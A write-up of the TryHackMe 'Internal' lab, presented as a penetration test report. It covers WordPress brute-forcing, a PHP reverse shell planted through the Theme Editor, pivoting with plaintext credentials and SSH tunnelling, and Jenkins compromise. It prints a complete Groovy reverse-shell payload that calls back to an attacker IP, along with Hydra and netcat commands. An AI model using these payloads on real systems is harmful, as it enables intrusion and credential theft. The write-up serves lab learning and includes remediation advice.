#  TryHackMe: Internal — Penetration Testing Write-Up

![Room Banner](PoC/222b3e855f88a482c1267748f76f90e0.jpeg)


## 📋 Room Information
- **Platform:** TryHackMe
- **Room Name:** Internal
- **Difficulty:** Hard
- **Category / Domain:** Penetration Testing / Web Exploitation / Privilege Escalation
- **Author:** MD.SYFUL HAQUE
- **Tools Used:** Nmap, Gobuster, WPScan, Hydra, SSH (Port Forwarding), Netcat, LinPEAS
---


## 📋 Executive Summary

This report documents a black-box penetration test conducted against the **Internal** virtual environment (`internal.thm`). The objective was to identify security weaknesses across external, web application, and internal network surfaces, demonstrate impact by capturing `user.txt` and `root.txt`, and provide actionable remediation steps.

### Key Attack Path
1. **Web Enumeration:** Discovered a hidden WordPress installation under `/blog`.
2. **Initial Foothold:** Brute-forced the WordPress `admin` account and injected a PHP reverse shell via the Theme Editor.
3. **Lateral Movement:** Located plaintext user credentials in `/opt/wp-save.txt` to pivot to the `aubreanna` user.
4. **Internal Pivoting:** Discovered an internal Jenkins instance (`172.17.0.2:8080`) and exposed it via SSH local port forwarding.
5. **Privilege Escalation:** Brute-forced the Jenkins login, executed a Groovy reverse shell inside the Docker container, and extracted host `root` credentials from `/opt/note.txt`.

---

## 🎯 Scope & Rules of Engagement

* **Target Domain:** `internal.thm`
* **Assessment Type:** Black-Box Penetration Test
* **Primary Objectives:** Capture `user.txt` and `root.txt`
* **Host Configuration:**
  ```bash
  echo "10.48.151.143 internal.thm" | sudo tee -a /etc/hosts
  ```
#### 📸 Proof of Concept (PoC):

 ![Host Configuration](./PoC/Screenshot_19.png)

*Figure 1.0: Modifying and verifying `/etc/hosts` to map the target IP address `10.49.167.94` to the local domain `internal.thm` for virtual host resolution.*


---

## 🔍 1. Reconnaissance & Enumeration

### Port Scanning
An initial Nmap scan was performed to identify open ports and running services:

```bash
nmap -sS -sV -sC -vv -T5 10.48.151.143 -oN scan.txt -A
```
**Output**

>22/tcp open  ssh  syn-ack ttl 62 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)

>80/tcp open  http    syn-ack ttl 62 Apache httpd 2.4.29 ((Ubuntu))


#### 📸 Proof of Concept (PoC):

 ![Nmap Scan](./PoC/Screenshot_2.png)
 ![Nmap Scan](./PoC/Screenshot_3.png)

*Figure 1.1: Aggressive Nmap service and version scan against `10.48.151.143`, identifying open ports `22/tcp` (OpenSSH 7.6p1) and `80/tcp` (Apache httpd 2.4.29).*


### Web Directory Enumeration
Navigating to `http://internal.thm` displayed the default Apache2 Ubuntu page. Directory fuzzing with `gobuster` revealed hidden paths:

```bash
http://internal.thm/
```
```bash
gobuster dir -u http://internal.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,html,txt
```

* **`/blog`** — WordPress CMS installation
* **`/phpmyadmin`** — phpMyAdmin login portal


---

#### 📸 Proof of Concept (PoC):

![Web Directory Enumeration](./PoC/Screenshot_18.png)

*Figure 1.2: Navigating to `http://10.49.167.94` in the browser confirms an active web server hosting the default Apache2 Ubuntu landing page over unencrypted HTTP.*

![Gobuster Directory Enumeration](./PoC/Screenshot_4.png)
![Gobuster Directory Enumeration](./PoC/Screenshot_5.png)

*Figure 1.3: Directory brute-forcing results from `gobuster` against `http://internal.thm`, confirming the presence of `/blog` (Status: 301) and `/phpmyadmin` (Status: 301).*



## 🌐 2. Web Application Exploitation (Initial Foothold)

### WordPress User & Password Enumeration
Using `wpscan` against `http://internal.thm/blog`, the valid username `admin` was identified, followed by a dictionary attack using `rockyou.txt`:

Users Enumeration

```bash
wpscan --url http://internal.thm/blog -e u
```

Password Brute-Force

```bash
wpscan --url http://internal.thm/blog -U admin -P /usr/share/wordlists/rockyou.txt
```

* **Discovered Credentials:** `admin : my2boys`



#### 📸 Proof of Concept (PoC):

![Users Enumeration](./PoC/Screenshot_20.png)
![Users Enumeration](./PoC/Screenshot_21.png)

*Figure 2.1: Executing `wpscan --url http://internal.thm -e u` to enumerate WordPress users, identifying the valid username `admin`.*


![Password Brute-Force](./PoC/Screenshot_22.png)
![Password Brute-Force](./PoC/Screenshot_23.png)

*Figure 2.2: Performing a dictionary brute-force attack using `wpscan` with `rockyou.txt` against `http://internal.thm/blog`, successfully recovering the credentials `admin:my2boys`.*


####  WordPress Login Portal Discovery

Upon enumerating the `/blog` directory, the administrative authentication endpoint was identified at `/blog/wp-login.php`. Navigating to this URL confirms a publicly accessible WordPress login portal, which serves as a potential attack vector for credential brute-forcing or username enumeration.

```bash
http://internal.thm/blog/wp-login.php
```
or
```bash
http://1internal.thm/blog/wp-admin
```

#### 📸 Proof of Concept (PoC):

![WordPress Login Page](./PoC/Screenshot_24.png)

*Figure 2.3: Accessing `http://internal.thm` in the browser confirms an exposed WordPress administrative login portal.*



## 💥3. Exploitation: Reverse Shell via WordPress Theme Editor

**Target IP / Hostname:** `10.49.171.185` (`internal.thm`)  
**Target URL:** `http://internal.thm`  
**Modified File:** `404.php` (`Twenty Seventeen` Theme)  
**Attacker Listener:** `192.168.128.231:1234`  
**Compromised Context:** `uid=33(www-data) gid=33(www-data) groups=33(www-data)`  

### Steps to Reproduce

#### 1. Inject PHP Reverse Shell Payload
1. After authenticating to the WordPress Admin Dashboard (`admin` / `my2boys`), navigate to **Appearance** > **Theme Editor** in the left-hand menu.
2. Confirm that the active theme (**Twenty Seventeen**) is selected in the top-right dropdown menu.
3. Under the **Theme Files** sidebar on the right, select **404 Template (`404.php`)** to open it in the editor.
4. Replace the default contents of `404.php` with a PHP reverse shell script (`shell.php`) configured with the attacker's IP (`192.168.128.231`) and port (`1234`), then click **Update File**.


#### 📸 Proof of Concept (PoC):


![WordPress Administration Email Verification Bypass](./PoC/Screenshot_25.png)

*Figure 3.1: Successful WordPress administrative login showing the administration email verification prompt with the "Remind me later" option highlighted.*

![Figure X: Injecting PHP Reverse Shell Payload into WordPress 404.php Template](./PoC/Screenshot_8.png)

*Figure 3.2: Modifying the `404.php` template within the WordPress Theme Editor to inject a PHP reverse shell payload.*


#### 2. Start Netcat Listener
Start a Netcat listener on the attacking machine to catch the incoming callback:

```bash
nc -lvnp 1234
```

#### 3. Trigger the Payload

Trigger the modified template by browsing directly to the `404.php` URL (or any non-existent path under `/blog/`):

```text
http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php
```

#### 📸 Proof of Concept (PoC):

![Figure Y: Reverse Shell Connection Established as www-data on Port 1234](./PoC/Screenshot_9.png)

*Figure 3.3: Netcat listener receiving the reverse shell callback from `10.49.171.185` and confirming command execution as `www-data@internal`.*


#### 4. Stabilize the Interactive Shell
Once the reverse shell connects as `www-data`, spawn a fully interactive TTY bash shell using Python:
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Impact
Unrestricted file editing privileges within the WordPress administrative panel allow an attacker to execute arbitrary PHP code on the underlying Linux server (`Linux internal 4.15.0-112-generic`), granting initial foothold access as the `www-data` service account.


## 🔄 4. Lateral Movement (`www-data` → `aubreanna`)

During manual post-exploitation filesystem enumeration, a leftover plaintext credential file (`wp-save.txt`) was discovered inside `/opt`.

* **Sensitive File:** `/opt/wp-save.txt`
* **Discovered Credentials:** `aubreanna : bubb13guM!@#123`

### Steps to Reproduce

#### 1. Enumerate `/opt` and Extract Credentials
Inspect the `/opt` directory and read the contents of `wp-save.txt`:
```bash
cd /opt
ls -la
cat wp-save.txt
```

#### 2. Switch User & Retrieve `user.txt`
Authenticate as `aubreanna` via `su` (or connect directly over SSH for a fully interactive session):

* **Option A: Switch User (`su`)**
  ```bash
  su aubreanna
  # Password: bubb13guM!@#123

  cd /home/aubreanna
  ls -la
  cat user.txt
  ```

* **Option B: Direct SSH Access**
  ```bash
  ssh aubreanna@internal.thm
  # Password: bubb13guM!@#123

  cd /home/aubreanna
  ls -la
  cat user.txt
  ```

* **User Flag:** `THM{integer_d************}`

#### 📸 Proof of Concept (PoC):


![Figure x: Lateral Movement to aubreanna and User Flag Retrieval](./PoC/Screenshot_10.png)

*Figure 4.1: Reading plaintext credentials from `/opt/wp-save.txt`, authenticating as `aubreanna`, and capturing `user.txt`.*



## 🚇 5. Internal Enumeration & Pivoting

Checking network interfaces and active connections revealed an internal Docker subnet (`172.17.0.0/16`) with an internal service listening on `172.17.0.2:8080`:

```bash
ip a
ss -tulpn
```

To interact with the internal web service from the attacker machine, an SSH local port forward was created:

```bash
ssh -L 8080:172.17.0.2:8080 aubreanna@internal.thm
```

Navigating to `http://127.0.0.1:8080` in a local browser revealed a **Jenkins** login dashboard.


#### 📸 Proof of Concept (PoC):

![Internal Listening Ports Enumeration via ss](./PoC/Screenshot_11.png)

*Figure 5.1: Output of `ss -tulpn` showing an internal service listening on `127.0.0.1:8080` under the `aubreanna` user session.*


![SSH Local Port Forwarding to Internal Docker Service](./PoC/Screenshot_12.png)

*Figure 5.2: Establishing an SSH local port forward (`-L 8080:172.17.0.2:8080`) as `aubreanna` and identifying the `docker0` network interface (`172.17.0.1`).*


## 🚀 6. Privilege Escalation (Container ➔ Host `root`)

### Jenkins Exploitation
1. Brute-forced the Jenkins `admin` login using `hydra` / Burp Suite Intruder with `rockyou.txt`:
   ```bash
   hydra -l admin -P /usr/share/wordlists/rockyou.txt 127.0.0.1 -s 8080 http-post-form "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^:Invalid username or password"
   ```
* **Discovered Credentials:** `admin : spongebob`

#### 📸 Proof of Concept (PoC):






3. Navigated to **Manage Jenkins > Script Console** (`/script`).
4. Executed a Groovy reverse shell payload to gain access to the Jenkins Docker container:

```groovy
String host="192.168.128.231";
int port=5555;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


#### 📸 Proof of Concept (PoC):

![Jenkins Login Portal](./PoC/Screenshot_13.png)

*Figure 6.2: Internal Jenkins web authentication portal ("Welcome to Jenkins!") exposed on the internal Docker network, highlighting the username and password login fields.*

![Jenkins Administrative Dashboard](./PoC/Screenshot_14.png)

*Figure 6.3: Authenticated Jenkins administrative dashboard (`admin`), highlighting the **Manage Jenkins** option in the left sidebar used to access the Groovy Script Console.*

![Jenkins Script Console Reverse Shell Payload](./PoC/Screenshot_16.png)

*Figure 6.4: Jenkins Script Console populated with a Groovy reverse shell payload configured to connect back to `192.168.128.231` on port `5555`.*




After Getting Shell
```bash
python -c 'import pty; pty.spawn("/bin/bash")'
```

### Host Root Compromise
Enumerating `/opt` inside the Jenkins container uncovered another plaintext credential file:

```bash
cd /opt
ls -la
cat note.txt
```

* **Discovered Credentials:** `root : tr0ub13guM!@#123`


#### 📸 Proof of Concept (PoC):

![Jenkins Reverse Shell and Root Credential Discovery](./PoC/Screenshot_15.png)

*Figure 6.5: Reverse shell connection established as `jenkins@jenkins` on port `5555`, revealing `/opt/note.txt` containing the cleartext `root` password (`root:tr0ub13guM!@#123`).*





Using the recovered password, an SSH connection was established directly to the host as `root`:

```bash
ssh root@internal.thm
cd /root
ls -la
cat root.txt
```

* **Root Flag:** `THM{d0ck3r_d************}`


#### 📸 Proof of Concept (PoC):

![Root Shell Access and Flag Retrieval](./PoC/Screenshot_17.png)

*Figure 6.6: Successful SSH login as the `root` user on the `internal` host (`10.48.177.46`), displaying the contents of `/root` and capturing the final `root.txt` flag (`THM{...}`).*






## 🛠️ Remediation Recommendations

| Vulnerability | Risk Level | Remediation |
| :--- | :--- | :--- |
| **Weak Credentials & No Brute-Force Protection** | High | Enforce strong password policies across WordPress and Jenkins. Implement rate-limiting, account lockout mechanisms, or multi-factor authentication (MFA). |
| **WordPress Theme Editor Enabled** | Medium | Disable file editing within the WordPress dashboard by adding `define('DISALLOW_FILE_EDIT', true);` to `wp-config.php`. |
| **Plaintext Credentials Stored on Disk** | Critical | Remove sensitive files (`/opt/wp-save.txt`, `/opt/note.txt`) immediately. Use a dedicated secrets manager or environment variables with restricted permissions. |
| **Over-Privileged SSH Access** | High | Disable direct `root` login over SSH (`PermitRootLogin no` in `/etc/ssh/sshd_config`) and enforce key-based authentication. |

---



## ⚠️ Disclaimer
> This write-up is documented strictly for educational purposes and authorized security research within the TryHackMe lab environment.









